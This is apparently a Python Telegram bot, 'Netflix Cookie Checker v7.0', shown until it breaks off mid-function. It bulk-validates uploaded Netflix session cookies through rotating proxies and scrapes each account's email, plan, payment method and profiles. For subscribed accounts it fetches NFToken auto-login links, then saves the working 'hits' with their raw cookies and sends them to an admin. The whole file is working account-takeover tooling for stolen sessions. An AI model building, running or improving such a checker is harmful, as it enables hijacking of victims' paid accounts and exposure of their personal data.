# bot.py - Netflix Cookie Checker Bot v7.0
# Single-file edition with Pyrogram MTProto + Full VPS utilization
import asyncio
import aiohttp
import aiosqlite
import html
import json
import os
import platform
import psutil
import random
import re
import shutil
import signal
import string
import sys
import threading
import time
import unicodedata
import zipfile
import tempfile
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone
from functools import lru_cache
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Any
import ujson
import uvloop
from dataclasses import dataclass, field
from contextlib import suppress

# Ultra-fast event loop
asyncio.set_event_loop_policy(uvloop.EventLoopPolicy())

# Pyrogram - MTProto (much faster than Bot API for bulk operations)
from pyrogram import Client, filters, idle
from pyrogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, 
    InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton
)
from pyrogram.enums import ParseMode
from pyrogram.errors import FloodWait, UserNotParticipant

# Load env
from dotenv import load_dotenv
load_dotenv()

# ==================== VPS AUTO-DETECTION & OPTIMIZATION ====================
class VPSOptimizer:
    """Auto-detect and utilize 100% of VPS resources"""
    
    @staticmethod
    def detect():
        cpu_cores = os.cpu_count() or 1
        ram_total = psutil.virtual_memory().total
        ram_gb = ram_total / (1024**3)
        storage = shutil.disk_usage("/")
        
        # Network estimation
        net_speed = VPSOptimizer._estimate_network()
        
        # Calculate optimal settings for 3 CPU / 6GB specs
        optimal_threads = cpu_cores * 15  # 45 threads for 3 cores
        max_concurrent = cpu_cores * 30   # 90 concurrent for 3 cores
        memory_limit = int(ram_gb * 0.75 * 1024)  # 4.5GB for 6GB RAM
        
        return {
            "cpu_cores": cpu_cores,
            "ram_gb": round(ram_gb, 1),
            "storage_gb": round(storage.total / (1024**3), 1),
            "network_mbps": net_speed,
            "threads": optimal_threads,
            "max_concurrent": max_concurrent,
            "memory_limit_mb": memory_limit,
            "estimated_cpm": int((optimal_threads / 2.0) * 60)  # ~1350 CPM for 3 cores
        }
    
    @staticmethod
    def _estimate_network():
        try:
            import speedtest
            st = speedtest.Speedtest()
            st.get_best_server()
            return round(st.download() / 1_000_000, 1)
        except:
            return 1000  # Assume 1Gbps if can't test
    
    @staticmethod
    def get_system_stats():
        """Real-time system stats for dashboard"""
        cpu = psutil.cpu_percent(interval=0.1)
        mem = psutil.virtual_memory()
        disk = psutil.disk_usage("/")
        net = psutil.net_io_counters()
        
        return {
            "cpu_percent": cpu,
            "ram_percent": mem.percent,
            "ram_used_gb": mem.used / (1024**3),
            "ram_total_gb": mem.total / (1024**3),
            "disk_percent": disk.percent,
            "network_mb_sent": net.bytes_sent / (1024**2),
            "network_mb_recv": net.bytes_recv / (1024**2)
        }

VPS = VPSOptimizer.detect()

# ==================== CONFIGURATION ====================
APP_VERSION = "7.0.0-pyrogram"
BASE_DIR = Path(__file__).parent.absolute()

# API Credentials (from .env)
API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH", "")
BOT_TOKEN = os.getenv("BOT_TOKEN", "")
ADMIN_ID = int(os.getenv("ADMIN_ID", "0"))

# Paths
COOKIES_FOLDER = BASE_DIR / "cookies"
RESULTS_FOLDER = BASE_DIR / "Results"
ACTIVE_FOLDER = RESULTS_FOLDER / "Active_Subscriptions"
VPS_FOLDER = BASE_DIR / "vps_upload"
TEMP_FOLDER = BASE_DIR / "temp"
DB_PATH = BASE_DIR / "checker.db"
PROXY_FILE = BASE_DIR / "proxy.txt"

# Performance settings (auto-optimized)
MAX_WORKERS = VPS["cpu_cores"] * 5  # 15 workers for 3 cores
MAX_CONCURRENT = VPS["max_concurrent"]  # 90 for 3 cores
DEFAULT_THREADS = VPS["threads"]  # 45 for 3 cores
ESTIMATED_CPM = VPS["estimated_cpm"]

# ==================== ANIMATED DASHBOARD ====================
class Dashboard:
    """Beautiful animated terminal dashboard"""
    
    SPINNER = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
    BLOCKS = "█▓▒░"
    
    def __init__(self):
        self.frame = 0
        self.running = False
        self._task = None
        
    async def start(self, stats_getter):
        """Start animated dashboard"""
        self.running = True
        self._task = asyncio.create_task(self._loop(stats_getter))
        
    async def stop(self):
        self.running = False
        if self._task:
            self._task.cancel()
            
    async def _loop(self, stats_getter):
        while self.running:
            self.render(stats_getter())
            self.frame = (self.frame + 1) % len(self.SPINNER)
            await asyncio.sleep(0.1)  # 10 FPS
            
    def render(self, stats: Dict):
        """Render beautiful dashboard"""
        os.system("cls" if os.name == "nt" else "clear")
        
        spinner = self.SPINNER[self.frame]
        sys_stats = VPSOptimizer.get_system_stats()
        
        # Header
        print(f"\033[96m{'═' * 105}\033[0m")
        print(f"\033[95m  {spinner} NETFLIX COOKIE CHECKER v{APP_VERSION} │ PYROGRAM MTProto │ FULL VPS UTILIZATION\033[0m")
        print(f"\033[96m{'═' * 105}\033[0m")
        
        # VPS Specs Bar
        print(f"\033[90m  CPU: {VPS['cpu_cores']} cores @ {sys_stats['cpu_percent']}% │ RAM: {sys_stats['ram_used_gb']:.1f}/{sys_stats['ram_total_gb']:.1f}GB ({sys_stats['ram_percent']}%) │ Network: {VPS['network_mbps']}Mbps\033[0m")
        print(f"\033[90m  Threads: {DEFAULT_THREADS} │ Concurrent: {MAX_CONCURRENT} │ Target CPM: {ESTIMATED_CPM:,}\033[0m")
        print()
        
        # Progress Box
        total = stats.get("total", 0)
        processed = stats.get("processed", 0)
        left = total - processed
        percent = (processed / total * 100) if total > 0 else 0
        
        bar_len = 60
        filled = int(bar_len * percent / 100)
        bar = "█" * filled + "░" * (bar_len - filled)
        
        print(f"\033[94m┌{'─' * 103}┐\033[0m")
        print(f"\033[94m│\033[0m \033[93m📊 PROGRESS\033[0m")
        print(f"\033[94m│\033[0m \033[92m{bar}\033[0m \033[93m{percent:.1f}%\033[0m")
        print(f"\033[94m│\033[0m Processed: \033[92m{processed:,}\033[0m / \033[93m{total:,}\033[0m │ Remaining: \033[91m{left:,}\033[0m")
        print(f"\033[94m└{'─' * 103}┘\033[0m")
        print()
        
        # Performance Box
        elapsed = stats.get("elapsed", timedelta(0))
        cpm = stats.get("cpm", 0)
        
        # Calculate remaining
        if cpm > 0 and left > 0:
            remaining = str(timedelta(seconds=int((left / cpm) * 60)))
        else:
            remaining = "Calculating..."
            
        print(f"\033[94m┌{'─' * 103}┐\033[0m")
        print(f"\033[94m│\033[0m \033[93m🚀 PERFORMANCE\033[0m")
        print(f"\033[94m│\033[0m CPM: \033[92m{cpm:,}\033[0m (Target: {ESTIMATED_CPM:,}) │ ELAPSED: \033[92m{elapsed}\033[0m │ REMAINING: \033[93m{remaining}\033[0m")
        print(f"\033[94m└{'─' * 103}┘\033[0m")
        print()
        
        # Hits & Stats Box
        hits = stats.get("hits", 0)
        free = stats.get("free", 0)
        bad = stats.get("bad", 0)
        errors = stats.get("errors", 0)
        unknown = stats.get("unknown", 0)
        active = stats.get("active_subs", 0)
        
        total_hits = hits + free
        
        print(f"\033[94m┌{'─' * 103}┐\033[0m")
        print(f"\033[94m│\033[0m \033[93m💎 RESULTS\033[0m")
        print(f"\033[94m│\033[0m TOTAL HITS: \033[92m{total_hits:,}\033[0m")
        
        # Plan breakdown with colors
        plans = stats.get("plans", {})
        plan_colors = {
            "Premium": "\033[95m",
            "Standard": "\033[96m",
            "Standard With Ads": "\033[94m",
            "Basic": "\033[92m",
            "Mobile": "\033[93m",
            "Free": "\033[90m"
        }
        
        for plan in ["Premium", "Standard", "Standard With Ads", "Basic", "Mobile", "Free"]:
            count = plans.get(plan, 0)
            color = plan_colors.get(plan, "\033[0m")
            print(f"\033[94m│\033[0m   {plan:.<20}: {color}{count:,}\033[0m")
        
        print(f"\033[94m│\033[0m Active Subs: \033[92m{active:,}\033[0m")
        print(f"\033[94m│\033[0m BAD ACCOUNTS: \033[91m{bad:,}\033[0m")
        print(f"\033[94m│\033[0m ERRORS: \033[91m{errors:,}\033[0m")
        print(f"\033[94m│\033[0m UNKNOWN: \033[93m{unknown:,}\033[0m")
        print(f"\033[94m└{'─' * 103}┘\033[0m")
        print()
        
        # Last Hit
        last_hit = stats.get("last_hit")
        if last_hit:
            print(f"\033[94m┌{'─' * 103}┐\033[0m")
            print(f"\033[94m│\033[0m \033[93m🔥 LAST HIT\033[0m")
            print(f"\033[94m│\033[0m {last_hit[:100]}")
            print(f"\033[94m└{'─' * 103}┘\033[0m")
            print()
        
        # System Box
        print(f"\033[94m┌{'─' * 103}┐\033[0m")
        print(f"\033[94m│\033[0m \033[93m⚙️ SYSTEM\033[0m")
        print(f"\033[94m│\033[0m THREADS: \033[92m{DEFAULT_THREADS}\033[0m │ PID: \033[92m{os.getpid()}\033[0m │ CPU: \033[92m{sys_stats['cpu_percent']}%\033[0m")
        print(f"\033[94m│\033[0m Network: ↑{sys_stats['network_mb_sent']:.1f}MB ↓{sys_stats['network_mb_recv']:.1f}MB │ Disk: {sys_stats['disk_percent']}%")
        print(f"\033[94m└{'─' * 103}┘\033[0m")
        
        # Footer
        print(f"\033[96m{'═' * 105}\033[0m")
        print(f"\033[90m  {spinner} Processing... │ Press Ctrl+C to stop │ Pyrogram MTProto Active\033[0m")

# ==================== DATA CLASSES ====================
@dataclass
class CookieResult:
    email: str = ""
    country: str = ""
    plan: str = ""
    quality: str = ""
    streams: str = ""
    payment: str = ""
    next_billing: str = ""
    profiles: List[str] = field(default_factory=list)
    is_subscribed: bool = False
    is_extra_member: bool = False
    on_hold: bool = False
    nftoken: Optional[str] = None
    nftoken_expires: Optional[str] = None
    raw_cookies: str = ""
    user_guid: str = ""

# ==================== UTILITIES ====================
def fast_decode(value: Any) -> Optional[str]:
    if value is None:
        return None
    if not isinstance(value, str):
        value = str(value)
    if "\\" not in value and "&" not in value:
        return value.strip() or None
    
    cleaned = html.unescape(value)
    for src, tgt in {"\\x20": " ", "\\u00A0": " ", "&nbsp;": " "}.items():
        if src in cleaned:
            cleaned = cleaned.replace(src, tgt)
    
    cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), cleaned)
    return re.sub(r"\s+", " ", cleaned).strip() or None

@lru_cache(maxsize=2048)
def normalize_plan(plan_name: str) -> str:
    if not plan_name:
        return "unknown"
    simplified = unicodedata.normalize("NFKD", plan_name)
    simplified = "".join(c for c in simplified if not unicodedata.combining(c))
    return re.sub(r"[^\w]+", "_", simplified.lower()).strip("_") or "unknown"

def format_plan(plan_key: str) -> str:
    labels = {
        "premium": "Premium", "standard": "Standard", 
        "standard_with_ads": "Standard With Ads",
        "basic": "Basic", "mobile": "Mobile", 
        "free": "Free", "unknown": "Unknown"
    }
    return labels.get(plan_key, plan_key.replace("_", " ").title())

# ==================== COOKIE PARSER ====================
class CookieParser:
    NAMES = {"NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent"}
    REQUIRED = {"NetflixId"}
    
    @classmethod
    def parse(cls, content: str) -> Optional[Dict[str, str]]:
        if content.strip().startswith(("{", "[")):
            try:
                data = ujson.loads(content)
                if isinstance(data, dict):
                    data = data.get("cookies", data.get("items", [data]))
                if isinstance(data, list):
                    return cls._parse_json(data)
            except:
                pass
        
        if "\t" in content:
            return cls._parse_netscape(content)
        
        return cls._parse_raw(content)
    
    @classmethod
    def _parse_json(cls, data: list) -> Optional[Dict[str, str]]:
        cookies = {}
        for item in data:
            if isinstance(item, dict):
                name = item.get("name", "")
                if name in cls.NAMES:
                    cookies[name] = item.get("value", "")
        return cookies if cls.REQUIRED.issubset(cookies.keys()) else None
    
    @classmethod
    def _parse_netscape(cls, content: str) -> Optional[Dict[str, str]]:
        cookies = {}
        for line in content.splitlines():
            if line.startswith("#") or not line.strip():
                continue
            parts = line.split("\t")
            if len(parts) >= 7 and parts[5] in cls.NAMES:
                cookies[parts[5]] = parts[6]
        return cookies if cls.REQUIRED.issubset(cookies.keys()) else None
    
    @classmethod
    def _parse_raw(cls, content: str) -> Optional[Dict[str, str]]:
        cookies = {}
        for match in re.finditer(r"(NetflixId|SecureNetflixId|nfvdid|OptanonConsent)[=:]\s*([^;\s]+)", content):
            cookies[match.group(1)] = match.group(2)
        return cookies if cls.REQUIRED.issubset(cookies.keys()) else None

# ==================== NETFLIX API ====================
class NetflixAPI:
    BASE_URL = "https://www.netflix.com/account/membership"
    NFTOKEN_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
    
    def __init__(self):
        self.session: Optional[aiohttp.ClientSession] = None
        self.semaphore = asyncio.Semaphore(MAX_CONCURRENT)
        
    async def __aenter__(self):
        connector = aiohttp.TCPConnector(
            limit=MAX_CONCURRENT,
            limit_per_host=100,
            ttl_dns_cache=300,
            keepalive_timeout=60,
            enable_cleanup_closed=True
        )
        self.session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=20, connect=5),
            json_serialize=ujson.dumps
        )
        return self
    
    async def __aexit__(self, *args):
        if self.session:
            await self.session.close()
    
    async def check(self, cookies: Dict[str, str], proxy: Optional[str] = None) -> Tuple[str, Optional[CookieResult]]:
        async with self.semaphore:
            result = CookieResult()
            result.raw_cookies = "\n".join([f"{k}={v}" for k, v in cookies.items()])
            
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Accept-Encoding": "gzip, deflate, br",
            }
            
            proxy_url = f"http://{proxy}" if proxy and not proxy.startswith(("http", "socks")) else proxy
            
            try:
                async with self.session.get(
                    self.BASE_URL,
                    headers=headers,
                    cookies=cookies,
                    proxy=proxy_url,
                    ssl=False
                ) as resp:
                    
                    if resp.status != 200:
                        return f"http_{resp.status}", None
                    
                    text = await resp.text()
                    parsed = self._extract(text)
                    
                    if not parsed.get("country"):
                        return "incomplete", None
                    
                    # Fill result
                    result.email = parsed.get("email", "")
                    result.country = parsed.get("country", "")
                    result.plan = parsed.get("plan", "")
                    result.quality = parsed.get("quality", "")
                    result.streams = str(parsed.get("max_streams", ""))
                    result.payment = parsed.get("payment", "")
                    result.next_billing = parsed.get("next_billing", "")
                    result.profiles = parsed.get("profiles", [])
                    result.is_subscribed = parsed.get("is_subscribed", False)
                    result.is_extra_member = parsed.get("is_extra_member", False)
                    result.on_hold = parsed.get("on_hold", False)
                    result.user_guid = parsed.get("user_guid", "")
                    
                    # Get NFToken for hits
                    if result.is_subscribed and cookies.get("NetflixId"):
                        nftoken = await self._get_nftoken(cookies["NetflixId"])
                        if nftoken:
                            result.nftoken = nftoken.get("token")
                            result.nftoken_expires = nftoken.get("expires_at")
                    
                    return "hit" if result.is_subscribed else "free", result
                    
            except asyncio.TimeoutError:
                return "timeout", None
            except Exception as e:
                return f"error_{type(e).__name__}", None
    
    def _extract(self, text: str) -> Dict:
        info = {}
        
        # Try JSON first
        match = re.search(r'\{"data":\{.*\}\}', text[:200000])
        if match:
            try:
                data = ujson.loads(match.group(0))
                growth = data.get("data", {}).get("growthAccount", {})
                if growth:
                    info["email"] = fast_decode(growth.get("email", ""))
                    info["country"] = fast_decode(growth.get("countryOfSignUp", {}).get("code", ""))
                    info["user_guid"] = fast_decode(growth.get("ownerGuid", ""))
                    
                    plan = growth.get("currentPlan", {}).get("plan", {})
                    info["plan"] = fast_decode(plan.get("name", ""))
                    info["quality"] = fast_decode(plan.get("videoQuality", ""))
                    info["max_streams"] = plan.get("maxStreams", "")
                    
                    info["next_billing"] = fast_decode(growth.get("nextBillingDate", {}).get("localDate", ""))
                    
                    payment = growth.get("growthPaymentMethods", [])
                    if payment:
                        pm = payment[0]
                        info["payment"] = "CC" if "Card" in str(pm.get("__typename", "")) else fast_decode(pm.get("displayText", ""))
                    
                    profiles = growth.get("profiles", [])
                    info["profiles"] = [fast_decode(p.get("name", "")) for p in profiles if p.get("name")][:5]
                    
                    info["is_subscribed"] = "CURRENT_MEMBER" in str(growth.get("membershipStatus", "")).upper()
                    return info
            except:
                pass
        
        # Regex fallback
        patterns = {
            "email": [r'"emailAddress"\s*:\s*"([^"]+)"', r'"loginId"\s*:\s*"([^"]+)"'],
            "country": [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup":\s*"([^"]+)"'],
            "plan": [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"'],
        }
        
        for key, pats in patterns.items():
            for pat in pats:
                m = re.search(pat, text)
                if m:
                    info[key] = fast_decode(m.group(1))
                    break
        
        info["is_subscribed"] = bool(info.get("plan")) or "CURRENT_MEMBER" in text
        info["is_extra_member"] = any(x in text.lower() for x in ["extra member", "miembro extra"])
        info["on_hold"] = '"isUserOnHold":true' in text.lower()
        
        return info
    
    async def _get_nftoken(self, netflix_id: str) -> Optional[Dict]:
        headers = {
            "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
            "x-netflix.context.app-version": "15.48.1",
            "Cookie": f"NetflixId={netflix_id}"
        }
        
        params = {
            "appVersion": "15.48.1",
            "device_type": "NFAPPL-02-",
            "idiom": "phone",
            "iosVersion": "15.8.5",
            "path": '["account","token","default"]',
            "responseFormat": "json"
        }
        
        try:
            async with self.session.get(
                self.NFTOKEN_URL,
                params=params,
                headers=headers,
                ssl=False
            ) as resp:
                if resp.status == 200:
                    data = await resp.json(loads=ujson.loads)
                    token_data = data.get("value", {}).get("account", {}).get("token", {}).get("default", {})
                    token = token_data.get("token")
                    if token:
                        expires = token_data.get("expires", int(time.time()) + 3600)
                        return {
                            "token": token,
                            "expires_at": datetime.fromtimestamp(
                                expires if len(str(expires)) == 10 else expires/1000, 
                                tz=timezone.utc
                            ).strftime("%Y-%m-%d %H:%M:%S UTC")
                        }
        except:
            pass
        return None

# ==================== DATABASE ====================
class Database:
    def __init__(self):
        self.db = None
    
    async def __aenter__(self):
        self.db = await aiosqlite.connect(DB_PATH)
        await self.db.execute("PRAGMA journal_mode=WAL")
        await self.db.execute("""
            CREATE TABLE IF NOT EXISTS hits (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                email TEXT UNIQUE,
                country TEXT,
                plan TEXT,
                status TEXT,
                nftoken TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        await self.db.commit()
        return self
    
    async def __aexit__(self, *args):
        if self.db:
            await self.db.close()
    
    async def save(self, result: CookieResult):
        await self.db.execute(
            "INSERT OR REPLACE INTO hits (email, country, plan, status, nftoken) VALUES (?, ?, ?, ?, ?)",
            (result.email, result.country, result.plan, 
             "hit" if result.is_subscribed else "free", result.nftoken)
        )
        await self.db.commit()

# ==================== MAIN BOT ====================
class NetflixBot:
    def __init__(self):
        self.app = Client(
            "netflix_checker",
            api_id=API_ID,
            api_hash=API_HASH,
            bot_token=BOT_TOKEN,
            workers=MAX_WORKERS
        )
        self.api: Optional[NetflixAPI] = None
        self.db: Optional[Database] = None
        self.dashboard = Dashboard()
        self.stats = {
            "processed": 0, "total": 0, "hits": 0, "free": 0,
            "bad": 0, "errors": 0, "unknown": 0, "active_subs": 0,
            "plans": {p: 0 for p in ["Premium", "Standard", "Standard With Ads", "Basic", "Mobile", "Free"]},
            "last_hit": None,
            "start_time": datetime.now(),
            "running": False
        }
        self.queue = asyncio.Queue()
        self.executor = ThreadPoolExecutor(max_workers=MAX_WORKERS)
        
    async def initialize(self):
        # Setup folders
        for folder in [COOKIES_FOLDER, RESULTS_FOLDER, ACTIVE_FOLDER, VPS_FOLDER, TEMP_FOLDER]:
            folder.mkdir(parents=True, exist_ok=True)
        
        self.api = await NetflixAPI().__aenter__()
        self.db = await Database().__aenter__()
        
        # Register handlers
        self._setup_handlers()
        
        # Start workers
        for _ in range(MAX_WORKERS):
            asyncio.create_task(self._worker())
        
        # Start dashboard
        await self.dashboard.start(self._get_stats)
        
    def _setup_handlers(self):
        # No restriction - anyone can use
        self.app.on_message(filters.command("start"))(self.cmd_start)
        self.app.on_message(filters.command("analyze"))(self.cmd_analyze)
        self.app.on_message(filters.command("code"))(self.cmd_code)
        self.app.on_message(filters.command("check"))(self.cmd_check)
        self.app.on_message(filters.command("status"))(self.cmd_status)
        self.app.on_message(filters.command("stats"))(self.cmd_stats)
        self.app.on_message(filters.command("hits"))(self.cmd_hits)
        self.app.on_message(filters.command("stop"))(self.cmd_stop)
        self.app.on_message(filters.command("config"))(self.cmd_config)
        self.app.on_message(filters.command("menu"))(self.cmd_menu)
        self.app.on_message(filters.document)(self.handle_document)
        self.app.on_callback_query()(self.handle_callback)
        
    def _get_stats(self):
        self.stats["elapsed"] = datetime.now() - self.stats["start_time"]
        if self.stats["elapsed"].total_seconds() > 0:
            self.stats["cpm"] = int((self.stats["processed"] / self.stats["elapsed"].total_seconds()) * 60)
        else:
            self.stats["cpm"] = 0
        return self.stats
    
    async def cmd_start(self, client: Client, message: Message):
        user = message.from_user
        name = user.first_name or "User"
        username = f"@{user.username}" if user.username else name
        
        # Auto-setup bot commands
        await self._setup_commands()
        
        welcome = f"""
🎬 <b>Welcome {username}!</b>

<b>Netflix Cookie Checker v{APP_VERSION}</b>
<code>Pyrogram MTProto Edition</code>

<b>🖥️ VPS Status:</b>
• CPU: {VPS['cpu_cores']} cores ({psutil.cpu_percent()}%)
• RAM: {VPS['ram_gb']}GB ({psutil.virtual_memory().percent}% used)
• Network: {VPS['network_mbps']}Mbps
• Threads: {DEFAULT_THREADS} | CPM Target: {ESTIMATED_CPM:,}

<b>🚀 Commands:</b>
/analyze - Analyze cookie file
/code - Get source code
/check - Start checking
/status - Live dashboard
/stats - Statistics
/hits - Latest hits

<i>No restrictions - open access</i>
"""
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("🚀 Start Check", callback_data="check")],
            [InlineKeyboardButton("📊 Stats", callback_data="stats"),
             InlineKeyboardButton("⚙️ Config", callback_data="config")]
        ])
        
        await message.reply(welcome, parse_mode=ParseMode.HTML, reply_markup=keyboard)
    
    async def _setup_commands(self):
        """Auto-configure bot commands"""
        commands = [
            ("start", "Initialize bot"),
            ("analyze", "Analyze cookie file"),
            ("code", "Get bot source code"),
            ("check", "Start checking cookies"),
            ("status", "Live progress"),
            ("stats", "Statistics"),
            ("hits", "Latest hits"),
            ("stop", "Stop checking"),
            ("config", "VPS config"),
            ("menu", "Show menu"),
        ]
        try:
            await self.app.set_bot_commands(commands)
        except:
            pass
    
    async def cmd_analyze(self, client: Client, message: Message):
        """Analyze cookie file - no restrictions"""
        if not message.reply_to_message or not message.reply_to_message.document:
            await message.reply("❌ Reply to a cookie file with /analyze")
            return
        
        doc = message.reply_to_message.document
        if not doc.file_name.endswith(('.txt', '.json')):
            await message.reply("❌ Only .txt or .json files")
            return
        
        msg = await message.reply("🔍 <b>Analyzing...</b>", parse_mode=ParseMode.HTML)
        
        try:
            # Download
            file_path = await message.reply_to_message.download()
            content = Path(file_path).read_text()
            
            # Parse
            cookies = CookieParser.parse(content)
            if not cookies:
                await msg.edit("❌ <b>Invalid cookie file</b>\nNo NetflixId found", parse_mode=ParseMode.HTML)
                return
            
            # Quick check
            proxy = None
            if PROXY_FILE.exists():
                proxies = [p for p in PROXY_FILE.read_text().split("\n") if p and not p.startswith("#")]
                if proxies:
                    proxy = random.choice(proxies)
            
            status, result = await self.api.check(cookies, proxy)
            
            if result:
                plan = format_plan(normalize_plan(result.plan))
                text = f"""
✅ <b>Analysis Complete</b>

📧 <b>Email:</b> <code>{result.email}</code>
🌍 <b>Country:</b> {result.country}
📦 <b>Plan:</b> {plan}
🎞️ <b>Quality:</b> {result.quality}
📺 <b>Streams:</b> {result.streams}
💳 <b>Payment:</b> {result.payment}
📅 <b>Next Billing:</b> {result.next_billing}

<b>Status:</b> {'✅ HIT' if result.is_subscribed else '🆓 FREE'}
"""
                if result.nftoken:
                    text += f"\n🔑 <b>NFToken:</b> <code>{result.nftoken[:30]}...</code>"
                
                await msg.edit(text, parse_mode=ParseMode.HTML)
            else:
                await msg.edit(f"❌ <b>Check failed:</b> <code>{status}</code>", parse_mode=ParseMode.HTML)
            
            # Cleanup
            Path(file_path).unlink(missing_ok=True)
            
        except Exception as e:
            await msg.edit(f"❌ <b>Error:</b> <code>{str(e)[:200]}</code>", parse_mode=ParseMode.HTML)
    
    async def cmd_code(self, client: Client, message: Message):
        """Send source code"""
        await message.reply("📦 <b>Source Code</b>\n\nSingle-file bot.py with Pyrogram MTProto", parse_mode=ParseMode.HTML)
        await message.reply_document("bot.py", caption="Netflix Checker Bot v" + APP_VERSION)
    
    async def cmd_check(self, client: Client, message: Message):
        """Start checking - no restrictions"""
        if self.stats["running"]:
            await message.reply("⚠️ Already running!")
            return
        
        cookie_files = list(COOKIES_FOLDER.glob("*.txt")) + list(COOKIES_FOLDER.glob("*.json"))
        
        if not cookie_files:
            await message.reply("❌ No cookies in /cookies folder. Send files first.")
            return
        
        self.stats["running"] = True
        self.stats["total"] = len(cookie_files)
        self.stats["start_time"] = datetime.now()
        
        msg = await message.reply(
            f"🚀 <b>Started</b>\n\n"
            f"Files: <code>{len(cookie_files)}</code>\n"
            f"Threads: <code>{DEFAULT_THREADS}</code>\n"
            f"CPM Target: <code>{ESTIMATED_CPM:,}</code>",
            parse_mode=ParseMode.HTML
        )
        
        # Queue files
        for f in cookie_files:
            content = f.read_text()
            await self.queue.put((f, content))
        
        await msg.edit(f"✅ <b>Queued {len(cookie_files)} files</b>\nUse /status for dashboard", parse_mode=ParseMode.HTML)
    
    async def _worker(self):
        """Background worker"""
        while True:
            try:
                file_path, content = await asyncio.wait_for(self.queue.get(), timeout=1.0)
                await self._process(file_path, content)
            except asyncio.TimeoutError:
                continue
            except Exception as e:
                print(f"Worker error: {e}")
    
    async def _process(self, file_path: Path, content: str):
        try:
            cookies = CookieParser.parse(content)
            if not cookies:
                self.stats["bad"] += 1
                self.stats["processed"] += 1
                return
            
            proxy = None
            if PROXY_FILE.exists():
                proxies = [p for p in PROXY_FILE.read_text().split("\n") if p and not p.startswith("#")]
                if proxies:
                    proxy = random.choice(proxies)
            
            status, result = await self.api.check(cookies, proxy)
            self.stats["processed"] += 1
            
            if result and status in ["hit", "free"]:
                await self.db.save(result)
                await self._save(result, content)
                
                # Update stats
                if status == "hit":
                    self.stats["hits"] += 1
                    plan = format_plan(normalize_plan(result.plan))
                    self.stats["plans"][plan] = self.stats["plans"].get(plan, 0) + 1
                    
                    # Check active
                    if result.next_billing:
                        try:
                            bill = datetime.fromisoformat(result.next_billing.replace("Z", "+00:00"))
                            if bill.date() > datetime.now().date():
                                self.stats["active_subs"] += 1
                        except:
                            pass
                else:
                    self.stats["free"] += 1
                    self.stats["plans"]["Free"] += 1
                
                self.stats["last_hit"] = f"{result.email} | {format_plan(normalize_plan(result.plan))} | {result.country}"
                
                # Notify admin
                if ADMIN_ID:
                    await self._notify(result)
                
                file_path.unlink(missing_ok=True)
            else:
                if status == "free":
                    self.stats["free"] += 1
                elif "http" in str(status) or "error" in str(status):
                    self.stats["errors"] += 1
                else:
                    self.stats["bad"] += 1
                    
        except Exception as e:
            print(f"Process error: {e}")
            self.stats["errors"] += 1
            self.stats["processed"] += 1
    
    async def _save(self, result: CookieResult, raw: str):
        plan = format_plan(normalize_plan(result.plan))
        if result.is_extra_member:
            plan = "Premium (Extra Member)"
        elif not result.is_subscribed:
            plan = "Free"
        
        folder = RESULTS_FOLDER / datetime.now().strftime("%Y-%m-%d") / plan
        folder.mkdir(parents=True, exist_ok=True)
        
        country = result.country[:2].upper() if result.country else "XX"
        filename = f"{country}_{plan.replace(' ', '_')}_{result.user_guid[:8] or 'unknown'}.txt"
        
        lines = [
            f"NETFLIX {'HIT' if result.is_subscribed else 'FREE'}",
            "=" * 50,
            f"Email: {result.email}",
            f"Country: {result.country}",
            f"Plan: {plan}",
            f"Quality: {result.quality}",
            f"Streams: {result.streams}",
            f"Payment: {result.payment}",
            f"Next Billing: {result.next_billing}",
            f"Profiles: {', '.join(result.profiles)}",
        ]
        
        if result.nftoken:
            lines.extend([
                "",
                "NFTOKEN:",
                f"Token: {result.nftoken}",
                f"Expires: {result.nftoken_expires}",
                f"PC: https://netflix.com/?nftoken={result.nftoken}",
                f"Mobile: https://netflix.com/unsupported?nftoken={result.nftoken}"
            ])
        
        lines.extend(["", "=" * 50, "COOKIES:", raw.strip()])
        
        file_path = folder / filename
        file_path.write_text("\n".join(lines))
        
        # Active subs
        if result.is_subscribed and result.next_billing:
            try:
                bill = datetime.fromisoformat(result.next_billing.replace("Z", "+00:00"))
                if bill.date() > datetime.now().date():
                    active_dir = ACTIVE_FOLDER / datetime.now().strftime("%Y-%m-%d") / plan
                    active_dir.mkdir(parents=True, exist_ok=True)
                    shutil.copy(file_path, active_dir / filename)
            except:
                pass
        
        # VPS folder
        vps_path = VPS_FOLDER / filename
        vps_path.write_text("\n".join(lines))
    
    async def _notify(self, result: CookieResult):
        status = "✅ HIT" if result.is_subscribed else "🆓 FREE"
        text = f"""
<b>{status} | Netflix</b>

📧 <code>{result.email}</code>
🌍 {result.country} | 📦 {format_plan(normalize_plan(result.plan))}
🎞️ {result.quality} | 📺 {result.streams}
💳 {result.payment}

{f"🔑 <code>{result.nftoken[:20]}...</code>" if result.nftoken else ""}
"""
        try:
            await self.app.send_message(ADMIN_ID, text, parse_mode=ParseMode.HTML)
        except:
            pass
    
    async def cmd_status(self, client: Client, message: Message):
        if not self.stats["running"]:
            await message.reply("⏸️ Idle")
            return
        
        stats = self._get_stats()
        text = f"""
🔄 <b>Live Status</b>

